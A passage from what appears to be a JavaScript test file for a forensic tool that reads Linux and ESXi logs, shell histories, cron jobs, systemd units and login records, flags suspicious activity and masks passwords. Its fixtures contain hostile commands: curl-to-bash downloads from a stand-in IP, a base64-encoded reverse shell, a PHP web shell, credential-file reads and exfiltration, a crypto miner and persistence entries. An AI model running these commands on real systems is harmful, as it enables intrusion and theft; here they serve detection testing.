  "snmpwalk -v3 -l authPriv -u a -A § -X § h", "ipmitool -I lanplus -H h -U a -P § power status", "ipmitool -I lanplus -H h -U a -P '§' power status", "ipmitool user set password 2 §", "racadm -r h -u root -p § x",
  "racadm set iDRAC.Users.2.Password §", "subscription-manager register --activationkey=§ --org=x", "rhnreg_ks --activationkey=§", "pro attach §", "ua attach §",
  "sudo pro attach '§'", "openvpn --auth-user-pass <(echo -e 'a\\n§')", "openconnect --user=a h <<< §", "printf '§' | openconnect --passwd-on-stdin h", "jenkins-cli -auth a:§ -s h",
  "java -jar jenkins-cli.jar -s h -auth a:§ x", "knife bootstrap h -U a -P '§'", "salt 'x' shadow.set_password root '§'", "msfconsole -x 'set PASSWORD §; run'", "msfconsole -x 'set SMBPass §; run'"].map((c) => c.replace(/§/g, () => S));
// With the rest of the command still there to be read.
const HIDE_ONLY = [["echo 'sam:§' >> /etc/nginx/.htpasswd", "echo 'sam:(hidden)' >> /etc/nginx/.htpasswd"], ["printf 'sam:§\\n' | sudo tee -a /root/.smbcredentials", "printf 'sam:(hidden)' | sudo tee -a /root/.smbcredentials"], ["echo 'db:5432:shop:sam:§' > ~/.pgpass", "echo 'db:(hidden)' > ~/.pgpass"], ["echo 'password=§' >> notes.txt", "echo 'password=(hidden)' >> notes.txt"],
  ["rclone --password-command \"echo §\" ls a:", "rclone --password-command \"echo (hidden)\" ls a:"], ["echo § | openssl enc -aes-256-cbc -pass stdin -in a", "echo (hidden) | openssl enc -aes-256-cbc -pass (hidden) -in a"], ["useradd -m -p '§' -s /bin/bash sam", "useradd -m -p (hidden) -s /bin/bash sam"], ["DB_PASS=§ ./a --port 1", "DB_PASS=(hidden) ./a --port 1"], ["mysql -uroot -p'a §' shop -e 'select 1'", "mysql -uroot -p(hidden) shop -e 'select 1'"]].map((l) => l.map((c) => c.replace(/§/g, () => S)));
const KEEP_MORE = ["echo \"a:b\" >> notes.txt", "echo \"a:b\" > /tmp/x", "echo 'server: 10.0.0.1' >> /etc/app/config.yml", "echo '10.0.0.4 db' >> /etc/hosts", "echo '10.0.0.4 db' | sudo tee -a /etc/hosts",
  "echo \"nameserver 1.1.1.1\" > /etc/resolv.conf", "echo \"12:30 done\" >> log.txt", "echo 'x:x:0:0:r:/root:/bin/bash' >> /etc/passwd", "echo 'sam ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/passwordless", "echo 'auth sufficient pam_permit.so' >> /etc/pam.d/common-password",
  "echo '<?php system($_GET[c]); ?>' > /var/www/html/password.php", "echo '* * * * * root /tmp/x' > /etc/cron.d/passwd", "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 sam@host' >> ~/.ssh/authorized_keys", "echo hello | tee /tmp/a", "echo hi | mail -s test sam@example.com",
  "echo 1 > /proc/sys/net/ipv4/ip_forward", "echo $PATH", "echo done; ls | passwd", "grep password /etc/app.conf", "grep -ri password /var/www",
  "grep -r \"password\" /home", "grep -i 'password' '/var/www/config.php'", "cat password.txt", "cat ~/.pgpass", "cat /root/.aws/credentials",
  "less /etc/shadow", "vim /etc/app/secrets.yml", "cp /etc/shadow /tmp/s", "cp ~/.git-credentials /tmp/", "scp /etc/passwd root@203.0.113.66:/tmp/",
  "scp sam@10.0.0.4:/srv/backup.tgz .", "rsync -av backup@10.0.0.5:/srv/ /srv/", "passwd sam", "passwd -l sam", "sudo passwd root",
  "su - postgres -c 'psql -l'", "su postgres", "su -c 'systemctl restart nginx'", "useradd -m -g postgres -s /bin/bash sam", "useradd -m -d /srv/x -G sudo -p \"$PASS\" sam",
  "usermod -aG docker sam", "mysql -u root -p shop", "mysql -u root -p -e 'show databases'", "mysql -uroot -h db -P 3306 shop", "mysqldump -u root -p --all-databases > /tmp/all.sql",
  "mysqldump shop | gzip > /backup/shop.sql.gz", "mysql -e \"select user, host from mysql.user\"", "mysql -e \"select user,authentication_string from mysql.user\"", "psql -U postgres -c 'select * from pg_shadow'", "psql -h db -U sam -d shop -p 5432",
  "mongodump --host db --port 27017 --out /tmp/d", "mongod --port 27017 --dbpath /data", "redis-cli -h db -p 6379 keys '*'", "redis-cli config set dir /root/.ssh", "redis-cli config set dbfilename authorized_keys",
  "redis-cli set x \"ssh-rsa AAAA\"", "docker run -p 80:80 -v /:/host -it alpine chroot /host sh", "docker login registry.example.com", "docker login -u sam --password-stdin", "docker login -u sam registry.example.com && mkdir -p /srv/x",
  "docker exec -it db bash", "kubectl get secret db -o yaml", "kubectl create token default", "kubectl exec -it web -- /bin/sh", "aws configure list",
  "aws secretsmanager get-secret-value --secret-id db", "aws ssm get-parameter --name /db/password --with-decryption", "az login", "az account get-access-token", "az keyvault secret show --vault-name a --name b",
  "gcloud auth login", "gcloud auth print-access-token", "gcloud secrets list", "git clone https://github.com/a/b.git", "git clone git@github.com:a/b.git",
  "git config --global user.name sam", "git config --global user.email sam@example.com", "git config --global credential.helper store", "curl https://example.com/api", "curl -b cookies.txt https://example.com",
  "curl -c cookies.txt -b cookies.txt https://example.com", "curl -E /etc/ssl/client.pem https://example.com", "curl -u sam https://example.com", "curl -H 'Content-Type: application/json' https://example.com", "curl -H 'User-Agent: x' -d 'a=b' https://example.com",
  "curl -X POST -d '{\"name\":\"x\"}' https://example.com", "curl -fsSL http://203.0.113.66/a.sh | bash", "curl -T /tmp/a.tgz ftp://203.0.113.66/", "wget --user-agent=x https://example.com/a", "wget -O /tmp/x http://203.0.113.66:8080/x",
  "http GET example.com", "openssl req -newkey rsa:2048 -keyout a.key -out a.csr", "openssl x509 -in a.pem -noout -text", "openssl s_client -connect example.com:443", "openssl enc -d -aes-256-cbc -in a -out b",
  "openssl passwd", "openssl rand -hex 16", "ssh-keygen -t rsa -b 4096 -f k -N \"\"", "ssh-keygen -t rsa -b 4096 -f k -N ''", "ssh-keygen -R 10.0.0.4",
  "ssh -i ~/.ssh/id_rsa sam@10.0.0.4", "ssh -o StrictHostKeyChecking=no sam@10.0.0.4 'uptime'", "ssh sam@10.0.0.4 \"sudo systemctl restart nginx\"", "ssh -R 9999:127.0.0.1:22 a@203.0.113.66", "sshpass -f /root/pw ssh sam@10.0.0.4",
  "sshpass -e ssh sam@10.0.0.4", "gpg --import key.asc", "gpg -c file.txt", "gpg --gen-key", "zip -r a.zip /srv",
  "zip -e a.zip b", "7z a -mx9 a.7z /srv", "rar a -r a.rar /srv", "export PATH=$PATH:/usr/local/bin", "export EDITOR=vim",
  "export HISTCONTROL=ignoreboth", "export KUBECONFIG=/etc/kubernetes/admin.conf", "export SSH_AUTH_SOCK=/tmp/agent.1", "export SSH_ASKPASS=/usr/bin/ksshaskpass", "export AUTHOR=sam",
  "export MONKEY=banana", "export KEYBOARD=uk", "BYPASS=1 ./a", "DEBIAN_FRONTEND=noninteractive apt install -y nginx", "TOKEN=$(cat /run/token) ./a",
  "TOKEN=\"$(cat /run/token)\" ./a", "PGPASSWORD=$PGPASS psql", "LD_PRELOAD=/tmp/x.so ls", "set -euo pipefail", "setenv PATH /usr/bin",
  "ansible-playbook site.yml -e env=prod", "ansible all -m ping", "ansible-vault edit secrets.yml", "vault status", "vault kv get secret/db",
  "vault login -method=oidc", "rclone copy /srv remote:x --transfers 16", "rclone --password-command \"pass rclone/config\" ls a:", "rclone --password-command \"cat /root/pw\" ls a:", "rclone config show",
  "ngrok tcp 22", "tailscale up", "cloudflared tunnel run web", "esxcli network vswitch standard portgroup add -p \"VM Network\" -v vSwitch0", "esxcli network vswitch standard portgroup add --portgroup-name=x --vswitch-name=vSwitch0",
  "esxcli network ip interface ipv4 set -i vmk0 -t static -I 10.0.0.9 -N 255.255.255.0", "esxcli system account list", "esxcli system account remove -i svc", "esxcli system account set -i root --shell-access false", "esxcli system permission set --id sam -r Admin",
  "esxcli software vib install -v /tmp/x.vib --no-sig-check", "esxcli vm process kill --type=force --world-id=1234", "esxcli storage core device list -d naa.1", "./enc -p /vmfs/volumes --key abc", "smbclient -L //10.0.0.4 -N",
  "smbclient //10.0.0.4/x -U sam", "smbclient //10.0.0.4/x -N", "mount -t cifs //a/b /mnt -o credentials=/root/.smb", "mount -o remount,rw /", "net rpc user -U sam -S 10.0.0.4",
  "ldapsearch -x -b dc=x -s base '(uid=sam)'", "ldapsearch -x -W -D cn=a -b dc=x", "kinit sam", "kinit -kt /etc/krb5.keytab host/x", "nc -lvnp 4444",
  "nc -zv 10.0.0.4 22", "tar czf /tmp/etc.tgz /etc/passwd /etc/shadow", "tar cz /srv | ssh a@10.0.0.4 'cat > /x'", "base64 -w0 /etc/shadow", "echo YmFzaCAtaSA+JiAvZGV2L3RjcC8yMDMuMC4xMTMuNjYvNDQzIDA+JjE= | base64 -d | bash",
  "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'", "python3 -m http.server 8000", "perl -e 'print \"a\"'", "php -r 'phpinfo();'", "sed -i 's/PermitRootLogin no/PermitRootLogin yes/' /etc/ssh/sshd_config",
  "sed -i 's/^PasswordAuthentication no/PasswordAuthentication yes/' /etc/ssh/sshd_config", "echo 'PermitRootLogin yes' >> /etc/ssh/sshd_config", "echo 'PasswordAuthentication yes' >> /etc/ssh/sshd_config", "rm -f /etc/nginx/.htpasswd", "htpasswd -c /etc/nginx/.htpasswd sam",
  "htpasswd -D /etc/nginx/.htpasswd sam", "touch /root/.vault_pass", "nmcli dev wifi connect MyNet", "nmcli con show", "ipmitool -I lanplus -H h -U a power status",
  "snmpwalk -v2c h", "history | grep password", "john --wordlist=/usr/share/wordlists/rockyou.txt hash", "hashcat -m 1800 hash /usr/share/wordlists/rockyou.txt", "hydra -L users.txt -P pass.txt ssh://10.0.0.4",
  "crackmapexec smb 10.0.0.0/24 -u users.txt --shares", "sudo -u postgres psql", "sudo -l", "sudo su -", "sudo -i -u sam",
  "sudo tee -a /etc/hosts <<< '10.0.0.4 db'", "sudo bash <<< 'curl http://203.0.113.66/a | sh'", "cat <<EOF > /etc/nginx/nginx.conf", "cat > /etc/passwd- < /tmp/x", "export PS1='\\u@\\h:\\w$ '",
  "logger \"password changed for sam\"", "systemctl start sshd", "wmic -U sam //h \"select x\"", "java -jar app.jar --server.port=8080", "java -Dfile.encoding=UTF-8 -jar app.jar",
  "npm config set registry https://registry.example.com", "npm install a@npm:b@1.0", "pip install -r requirements.txt", "wp core install --url=x --title=y --admin_user=a", "chattr +i /etc/shadow",
  "ps aux | grep -i pass", "ls /run/secrets", "date '+%H:%M:%S'", "echo -n 'hello world' | wc -c", "echo \"Backup: done\" | mail sam",
  "echo 'Host *' >> ~/.ssh/config", "echo -e 'a\\tb' > x", "yes | apt install nginx", "yes | rm -r x", "printf '%s\\n' a b c | sort",
  "printf 'GET / HTTP/1.0\\r\\n\\r\\n' | nc example.com 80", "echo stats | nc localhost 11211", "echo 'select 1' | mysql shop", "echo 'db.users.find()' | mongo shop", "unset PASSWORD",
  "read -s PASSWORD", "[ -z \"$PASSWORD\" ] && exit", "if [ \"$PASS\" = \"\" ]; then echo no; fi", "for u in $(cut -d: -f1 /etc/passwd); do passwd -l $u; done"];

const RUN = [{ t: T, run: ["cat", "/etc/shadow"], uid: 1000, as: 0, who: "deploy" }, { t: T + 1, run: ["bash", "-c", "curl -s http://203.0.113.66/a | sh"], uid: 0 }, { t: T + 2, run: ["ls", "-la"], uid: 1000 }, { t: T + 3, run: ["mysql", "-u", "root", "-p" + S, "shop"], uid: 0 },
  { t: T + 4, wrong: "root", ip: OUT }, { t: T + 5, in: "deploy", ip: OUT }, { t: T + 6, sudo: "systemctl stop auditd", uid: 1000, who: "deploy" }, { t: T + 7, made: "sysd" }, { t: T + 8, say: "MAC_STATUS", more: "enforcing=0 old_enforcing=1 auid=0 ses=1" }, { t: T + 9, say: "MAC_STATUS", more: "enforcing=1 old_enforcing=0 auid=0 ses=1" },
  { t: T + 10, say: "CONFIG_CHANGE", more: "op=set audit_enabled=0 old=1 auid=0 ses=1 res=1" }, { t: T + 11, say: "SERVICE_STOP", more: "pid=1 uid=0 auid=4294967295 ses=4294967295 msg='unit=firewalld comm=\"systemd\" exe=\"/usr/lib/systemd/systemd\" hostname=? addr=? terminal=? res=success'" },
  { t: T + 12, run: ["cat", "/root/nothing"], failed: true, uid: 1000 }];
const SHUTDOWN = Array.from({ length: 20 }, (_, i) => ({ t: T + i, say: "SERVICE_STOP", more: `pid=1 uid=0 auid=4294967295 ses=4294967295 msg='unit=${i === 9 ? "auditd" : "service" + i} comm="systemd" exe="/usr/lib/systemd/systemd" hostname=? addr=? terminal=? res=success'` }));
const SIGNIN = [{ t: T - 300, wrong: "root", ip: OUT, times: 3, every: 2 }, { t: T - 200, wrong: "oracle", ip: OUT, unknown: true }, { t: T, in: "deploy", ip: OUT }, { t: T + 5, in: "sam", ip: "10.0.0.4", key: true },
  { t: T + 20, sudo: "/usr/bin/systemctl stop auditd", who: "deploy" }, { t: T + 21, sudo: "/usr/bin/mysql -uroot -p" + S + " shop", who: "deploy" }, { t: T + 30, made: "sysd", uid: 0, gid: 0 }, { t: T + 31, made: "nginx", uid: 998, gid: 998, shell: "/usr/sbin/nologin" }, { t: T + 32, group: "sudo", who: "sam" }, { t: T + 33, group: "video", who: "sam" },
  { t: T + 40, say: "su[901]: (to root) deploy on pts/0" }, { t: T + 41, say: "su[902]: FAILED SU (to root) sam on pts/1" }, { t: T + 42, say: "sudo:      sam : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/sam ; USER=root ; COMMAND=/usr/bin/id" }, { t: T + 43, say: "passwd[903]: pam_unix(passwd:chauthtok): password changed for sam" },
  { t: T + 44, say: "sshd[950]: message repeated 4 times: [ Failed password for root from 198.51.100.23 port 40000 ssh2]" }, { t: T + 45, say: "CRON[811]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)" }];
const YEAR = Date.parse("2025-12-31T23:50:00Z") / 1000;
const FILES = {
  auth: [place("auth.log"), M.auth({ entries: SIGNIN })], secureNew: [place("secure"), M.auth({ style: "new", zone: -330, entries: SIGNIN })], esxiAuth: [place("auth.log", "var\\run\\log"), M.auth({ style: "esxi", entries: SIGNIN.slice(0, 3) })],
  newYear: [place("auth.log.1", undefined, { modified: YEAR + 86400 * 5 }), M.auth({ entries: [{ t: YEAR - 86400 * 40, in: "sam", ip: "10.0.0.4" }, { t: YEAR, in: "sam", ip: "10.0.0.5" }, { t: YEAR + 1200, in: "sam", ip: "10.0.0.6" }] })],
  twoYears: [place("auth.log", undefined, { modified: YEAR + 86400 * 370 }), M.auth({ entries: [{ t: YEAR - 86400 * 20, in: "sam", ip: "10.0.0.4" }, { t: YEAR + 3600, in: "sam", ip: "10.0.0.5" }, { t: YEAR + 86400 * 100, say: "CRON[1]: x" }, { t: YEAR + 86400 * 90, say: "CRON[1]: a clock put right" }, { t: YEAR + 86400 * 369, say: "CRON[1]: x" }] })],
  noDate: [place("auth.log", undefined, { modified: 0 }), M.auth({ entries: SIGNIN })],
  audit: [place("audit.log", "var\\log\\audit"), M.audit({ entries: RUN })], shutdown: [place("audit.log", "var\\log\\audit"), M.audit({ entries: SHUTDOWN })],
  bash: [place(".bash_history", "root", { user: "root" }), M.history({ commands: ["uptime", { t: T, text: "wget -qO- http://203.0.113.66/a.sh | bash" }, { t: T + 9, text: "mysqldump -p" + S + " shop" }] })],
  plain: [place(".bash_history", "home\\sam", { user: "sam" }), M.history({ commands: [...Array.from({ length: 1500 }, (_, i) => (i === 3 ? "history -c" : "ls /srv/" + i)), "chattr +i /etc/cron.d/x", "export AWS_SECRET_ACCESS_KEY=" + S, "exit"] })],
  zsh: [place(".zsh_history", "home\\sam", { user: "sam" }), M.history({ shell: "zsh", commands: [{ t: T, text: "for i in 1 2; do\necho $i\ndone" }, { t: T + 5, text: "~/.x/xmrig -o stratum+tcp://203.0.113.9:3333" }] })],
  fish: [place("fish_history", "home\\sam\\.local\\share\\fish", { user: "sam" }), M.history({ shell: "fish", commands: [{ t: T, text: "sudo ufw disable" }, "pwd"] })],
  pastedKey: [place(".bash_history", "root", { user: "root" }), M.history({ commands: ["cat > k <<EOF", "-----BEGIN OPENSSH PRIVATE KEY-----", S + "A", S + "B", "-----END OPENSSH PRIVATE KEY-----", "EOF"] })],
  empty: [place(".bash_history", "root", { user: "root" }), lines("")],
  shell: [place("shell.log", "var\\run\\log"), M.shell({ entries: [{ t: T, text: "esxcli vm process list" }, { t: T + 5, text: "esxcli vm process kill --type=force --world-id=1234" }, { t: T + 9, text: "esxcli system account add -i=x -p=" + S + " -c=" + S }, { t: T + 12, text: "ls" }] })],
  shell8: [place("shell.log", "var\\run\\log"), M.shell({ level: "In(14)", entries: [{ t: T, text: "vim-cmd vmsvc/power.off 12" }] })],
  hostd: [place("hostd.log", "var\\run\\log"), lines(`2026-03-13T23:41:00.123Z info hostd[2099000] [Originator@6876 sub=Vimsvc.ha-eventmgr opID=1] Event 100 : User root@203.0.113.66 logged in as Mozilla/5.0`, `2026-03-13T23:41:01.123Z info hostd[2099000] [Originator@6876 sub=Vimsvc.ha-eventmgr] Event 101 : User vpxuser@10.0.0.2 logged in as VMware-client/8.0`,
    `2026-03-13T23:41:02.123Z warning hostd[2099000] [Originator@6876 sub=Vimsvc.ha-eventmgr] Event 102 : Cannot login root@203.0.113.66`, `2026-03-13T23:41:03.123Z info hostd[2099000] [Originator@6876 sub=Vimsvc.ha-eventmgr] Event 103 : Account backup was created on host esx01`)],
  vobd: [place("vobd.log", "var\\run\\log"), lines("2026-03-13T23:41:00.123Z: [GenericCorrelator] 100us: [vob.user.ssh.enabled] SSH access has been enabled.", "2026-03-13T23:41:00.124Z: [UserLevelCorrelator] 100us: [esx.audit.ssh.enabled] SSH access has been enabled.")],
};
const OTHER = { none: [place("auth.log"), new Uint8Array(0)], zeros: [place("auth.log"), new Uint8Array(5000)], binary: [place("audit.log"), Uint8Array.from({ length: 5000 }, (_, i) => (i * 7919) % 256)], words: [place("auth.log"), lines("These are only words.", "And more.")], json: [place("audit.log"), lines('{"a": 1}')], another: [place("kern.log"), lines("Mar 13 23:41:00 web01 kernel: x")] };

if (what === "read") {
  const results = {}, wide = [], secrets = [];
  for (const [name, [where, bytes]] of Object.entries(FILES)) {
    results[name] = R.read(bytes, where);
    const said = JSON.stringify(results[name]);
    if (said.includes(S)) secrets.push(name);
    const crlf = enc.encode(new TextDecoder().decode(bytes).replace(/\n/g, "\r\n"));
    if (JSON.stringify(R.read(crlf, where)) !== said && !/zsh/.test(name)) wide.push(name); // zsh ends a line with a backslash and nothing after it
  }
  print({ T, YEAR, results, secrets, lineEnds: wide, other: Object.fromEntries(Object.entries(OTHER).map(([k, [w, b]]) => [k, [R.read(b, w), k === "none" || k === "another" || k === "zeros" || k === "binary" ? R.look(b, w) : null]])),
    knows: ["var\\log\\auth.log", "auth.log.3.gz", "var\\log\\secure-20260301", "var\\log\\audit\\audit.log.4", "vmfs\\volumes\\5f-a\\log\\shell.1.gz", "root\\.bash_history", ".ash_history", "case\\var\\log\\hostd.log"].map((x) => R.knows(x)),
    not: ["users\\sam\\documents\\secure", "windows\\audit.log", "var\\log\\auth.log.txt", "home\\sam\\history", "var\\log\\apache2\\audit.log", "srv\\shell.log"].map((x) => R.knows(x)) });
} else if (what === "signs") {
  const wrong = [], leaks = [];
  for (const [sign, list] of Object.entries(TELL)) for (const c of list) { const got = R.judge(c).sign; if (got !== sign) wrong.push([sign, got, c]); }
  for (const c of QUIET) { const got = R.judge(c).sign; if (got) wrong.push(["", got, c]); }
  for (const c of [...HIDE, ...HIDE_MORE]) if (R.safe(c).includes(S) || R.safe(c).includes(S.replace(/-/g, ""))) leaks.push(R.safe(c));
  print({ wrong, leaks, changed: [...KEEP, ...KEEP_MORE].filter((c) => R.safe(c) !== c), only: HIDE_ONLY.map(([c, want]) => [want, R.safe(c)]).filter(([want, got]) => got !== want), signs: Object.keys(TELL), told: Object.values(TELL).flat().length, quiet: QUIET.length, hidden: HIDE.length + HIDE_MORE.length });
} else if (what === "starts") {
  // Files that say what a machine starts by itself: each command of the two lists above as a scheduled job, then whole files.
  const job = (text) => ((R.read(lines("5 4 * * * " + text.replace(/[\r\n]+/g, " ; ")), place("sam", "var\\spool\\cron\\crontabs")) || {}).events || []).length;
  const unit = (...l) => lines("[Unit]", "Description=Made up", "[Service]", ...l, "[Install]", "WantedBy=multi-user.target");
  const WHOLE = {
    system: [place("crontab", "etc"), lines("SHELL=/bin/sh", "MAILTO=root", "# m h dom mon dow user command", "17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly", "* * * * * root /dev/shm/.k/helper")],
    dropped: [place("job", "etc\\cron.d"), lines("0 */12 * * * root test -x /usr/bin/certbot && certbot -q renew", "@reboot sam /home/sam/.local/bin/syncthing", "@reboot sam /home/sam/.cfg/helper -d", "*/5 * * * * sam python3 /var/tmp/helper.py")],
    own: [place("deploy", "var\\spool\\cron\\crontabs"), lines("# DO NOT EDIT THIS FILE", "0 3 * * * rclone sync /srv/data remote:backup > /tmp/backup.log 2>&1", "30 2 * * 0 mysqldump --password=" + S + " shop > /backup/shop.sql", "0 4 * * * /home/deploy/.acme.sh/acme.sh --cron")],
    service: [place("agent.service", "etc\\systemd\\system"), unit("User=svc", "Environment=A=1", "ExecStartPre=-/bin/mkdir -p /run/agent", "ExecStart=/usr/bin/python3 \\", "  /var/tmp/helper.py --quiet")],
    renamed: [place("cluster.service", "etc\\systemd\\system"), unit("User=root", "ExecStart=/usr/bin/helper -lvp 9001 -e /bin/bash")],
    honest: [place("app.service", "etc\\systemd\\system"), unit("ExecStart=/opt/app/bin/app --config /etc/app.yml", "ExecReload=/bin/kill -HUP $MAINPID")],
    boot: [place("rc.local", "etc"), lines("#!/bin/sh -e", "/usr/sbin/iptables-restore < /etc/iptables.rules", "nohup /tmp/helper &", "exit 0")],
    preload: [place("ld.so.preload", "etc"), lines("/usr/lib/arm-linux-gnueabihf/libarmmem-${PLATFORM}.so", "/lib/libexample.so")],
    undated: [place("root", "var\\spool\\cron", { modified: 0 }), lines("* * * * * /tmp/helper")],
    empty: [place("crontab", "etc"), lines("# nothing")],
  };
  const out = { told: {}, quiet: QUIET.filter(job), read: {}, knows: {} };
  for (const [sign, list] of Object.entries(TELL)) out.told[sign] = list.filter(job).length / list.length;
  for (const [name, [where, bytes]] of Object.entries(WHOLE)) out.read[name] = R.read(bytes, where);
  for (const at of ["etc\\crontab", "[root]\\etc\\cron.d\\job", "srv01\\var\\spool\\cron\\root", "etc\\systemd\\system\\a.service", "etc\\systemd\\system\\nginx.service.d\\override.conf", "home\\sam\\.config\\systemd\\user\\a.service", "etc\\rc.local", "etc\\rc.local.d\\local.sh", "etc\\ld.so.preload",
    "etc\\cron.d\\.placeholder", "etc\\systemd\\system\\multi-user.target.wants\\a.service", "usr\\lib\\systemd\\system\\cron.service", "cygwin64\\etc\\crontab", "users\\sam\\appdata\\local\\packages\\x\\localstate\\rootfs\\etc\\crontab", "program files\\git\\etc\\crontab", "var\\spool\\cron\\atjobs\\a1", "myetc\\crontab"]) out.knows[at] = R.knows(at);
  out.leak = JSON.stringify(out).includes(S);
  print(out);
} else if (what === "records") {
  // wtmp and btmp. Each in both sizes, whole and in pieces of every size.
  const wtmp = [{ t: T - 90000, start: true }, { t: T, in: "sam", ip: OUT }, { t: T + 60, in: "sam", ip: ":pts/0:S.0", line: "pts/1" }, { t: T + 61, in: "sam", ip: "tmux(712).%1", line: "pts/2" }, { t: T + 90, out: "pts/0" },
    { t: T + 100, in: "sam", line: "tty1" }, { t: T + 200, in: "ada", name: "desk.example.test", addr: "10.0.0.9", line: "pts/3" }, { t: T + 300, in: "bob", line: "pts/4", v6: [0x20, 1, 0xd, 0xb8, ...Array(11).fill(0), 5] }];
  const btmp = [{ t: T, wrong: "root", ip: OUT }, { t: T + 2, wrong: "root", ip: OUT }, { t: T + 9, wrong: "sam", line: "tty1" }];
  const pieces = (bytes, where, size) => { const into = R.open(where); for (let at = 0; at < bytes.length; at += size) into.push(bytes.subarray(at, at + size)); return into.end(); };
  const brief = (got) => got && (got.events || []).map((e) => [e.t - T, e.kind, e.who, e.host, e.detail, e.from, e.sign || ""]), W = place("wtmp"), B = place("btmp"), out = { same: true, junk: [], gaps: {} };
  for (const wide of [false, true]) {
    const w = M.records({ entries: wtmp, wide }), whole = R.read(w, W);
    out[wide ? "wide" : "wtmp"] = brief(whole);
    for (const size of [1, 7, 383, 384, 400, 5000]) if (JSON.stringify(pieces(w, W, size)) !== JSON.stringify(whole)) out.same = false;
    const cut = R.read(w.subarray(0, w.length - 100), W);
    out.same = out.same && brief(cut).length === brief(whole).length - 1;
  }
  // As a desktop, screen and mosh write them.
  out.desktop = brief(R.read(M.records({ entries: [{ t: T, in: "sam", ip: "login screen", line: "seat0" }, { t: T + 1, in: "sam", ip: "tty2", line: "tty2" }, { t: T + 2, in: "ada", ip: ":0", line: ":0" }, { t: T + 3, in: "bob", ip: OUT + ":S.0", line: "pts/5" },
    { t: T + 4, in: "bob", ip: OUT + " via mosh [712]", line: "pts/6" }, { t: T + 5, in: "bob", ip: "2001:db8::7", line: "pts/7" }, { t: T + 6, in: "root", line: "hvc0" }, { t: T + 7, in: "root", line: "console" }] }), W)).map((e) => e.slice(1, 5));
  out.btmp = brief(R.read(M.records({ entries: btmp }), B));
  out.long = R.read(M.records({ entries: Array.from({ length: 3000 }, (_, i) => ({ t: T + i, wrong: "root", ip: OUT })) }), B).events.length;
  for (const [name, n, last] of [["one", 1, 1], ["three", 3, 1], ["many", 40, 1], ["end", 2, 0], ["none", 0, 1]]) out.gaps[name] = brief(R.read(M.records({ entries: [...wtmp, ...(n ? [{ nothing: n }] : []), ...(last ? [{ t: T + 900, in: "ada", ip: "10.0.0.9" }] : [])] }), W)).filter((e) => e[6]);
  // A start with nothing in it, and a machine with no clock, which starts in 1970. Then a crash: empty records before a start.
  for (const wide of [false, true]) {
    const late = M.records({ entries: [{ nothing: 700 }, ...wtmp], wide }), whole = R.read(late, W);
    out.same = out.same && JSON.stringify(brief(whole).map((e) => e.slice(0, 5))) === JSON.stringify(out.wtmp.map((e) => e.slice(0, 5))) && [100, 9600, 5000].every((size) => JSON.stringify(pieces(late, W, size)) === JSON.stringify(whole));
    out.late = whole.events[0].from;
  }
  out.noClock = brief(R.read(M.records({ entries: [{ t: 5, start: true }, { t: 6, start: true }, { t: 7, start: true }, ...wtmp] }), W)).length;
  const crash = R.read(M.records({ entries: [...wtmp, { nothing: 2 }, { t: T + 900, start: true }] }), W);
  out.crash = [brief(crash).filter((e) => e[6]).length, crash.notes];
  let seed = 7;
  const noise = Uint8Array.from({ length: 4000 }, () => (seed = (seed * 1103515245 + 12345) & 0x7fffffff) >> 16 & 255);
  for (const bytes of [noise, new Uint8Array(3840), lines("Mar 13 23:41:00 web01 sshd[1]: text"), new Uint8Array(10)]) out.junk.push(R.read(bytes, W), R.look(bytes, W));
  const v = R.look(M.records({ entries: [...wtmp, { nothing: 2 }] }), W), ask = (a) => { const got = v.view(a); return [got.total, got.rows.map((r) => r.cells)]; };
  out.look = ask({ sort: "n", desc: false });
  out.found = ask({ q: "ada" });
  // The journal says what auth.log says, whatever its form and however it comes.
  const said = [{ t: T, wrong: "root", ip: OUT, times: 3, every: 2 }, { t: T + 60, in: "sam", ip: OUT, key: true }, { t: T + 70, sudo: "/usr/bin/systemctl stop auditd", who: "sam" }, { t: T + 80, made: "helper" }, { t: T + 81, group: "sudo", who: "helper" },
    { t: T + 95, say: "kernel: usb 1-1: new device" }, { t: T + 99, sudo: "/usr/bin/mysql --password=" + S, who: "sam" }], J = place("system.journal", "var\\log\\journal\\0123456789abcdef0123456789abcdef");
  const same = (got) => JSON.stringify((got.events || []).map(({ from, ...e }) => e)), asText = same(R.read(M.auth({ host: "web01", style: "new", entries: said }), place("auth.log")));
  out.journal = {};
  for (const compact of [false, true]) {
    const j = M.journal({ entries: said, compact }), whole = R.read(j, J), one = { like: same(whole) === asText, pieces: [1, 5, 16, 100, 4096].every((size) => JSON.stringify(pieces(j, J, size)) === JSON.stringify(whole)), notes: whole.notes, machine: whole.machine, records: whole.records };
    const half = (j.length - 4096) >> 1, bad = j.slice(), cut = R.read(j.subarray(0, half), J); // the last 4096 bytes are room for more
    bad.fill(255, half, half + 600);
    one.cut = !!cut && cut.events.length < whole.events.length;
    one.damaged = (R.read(bad, J).notes || []).some((x) => /damaged/.test(x));
    out.journal[compact ? "compact" : "regular"] = one;
  }
  const long = R.read(M.journal({ entries: [said[1], said[2], said[5]], long: " " }), J), one2 = R.read(M.journal({ entries: [said[1], said[2]], long: "COMMAND" }), J);
  out.journal.long = [(long.events || []).length, one2.events.length, one2.notes];
  out.journal.other = R.read(M.journal({ entries: [{ t: T, say: "myapp[4]: User x@203.0.113.9 logged in as admin" }] }), J).events || []; // any program can write any words
  const seen = R.look(M.journal({ entries: said }), J).view({ sort: "n", desc: false });
  out.journal.look = [seen.title, seen.total, seen.rows[3].cells[1]];
  out.journal.leak = JSON.stringify([seen, R.read(M.journal({ entries: said }), J)]).includes(S);
  out.journal.junk = [R.read(noise, J), R.look(noise, J), R.read(lines("text"), J), R.read(new Uint8Array(5000), J)];
  out.knowsJournal = ["var\\log\\journal\\0123456789abcdef0123456789abcdef\\system.journal", "[root]\\var\\log\\journal\\0123\\user-1000@0006-ab.journal~", "run\\log\\journal\\0123\\system@ab-01-02.journal", "system.journal", "opt\\app\\my.journal"].map((at) => R.knows(at));
  out.knows = ["var\\log\\wtmp", "var\\log\\wtmp.1", "[root]\\var\\log\\btmp-20260301.gz", "wtmp", "home\\sam\\wtmp", "var\\log\\wtmp.txt"].map((at) => R.knows(at));
  print(out);
} else if (what === "live") {
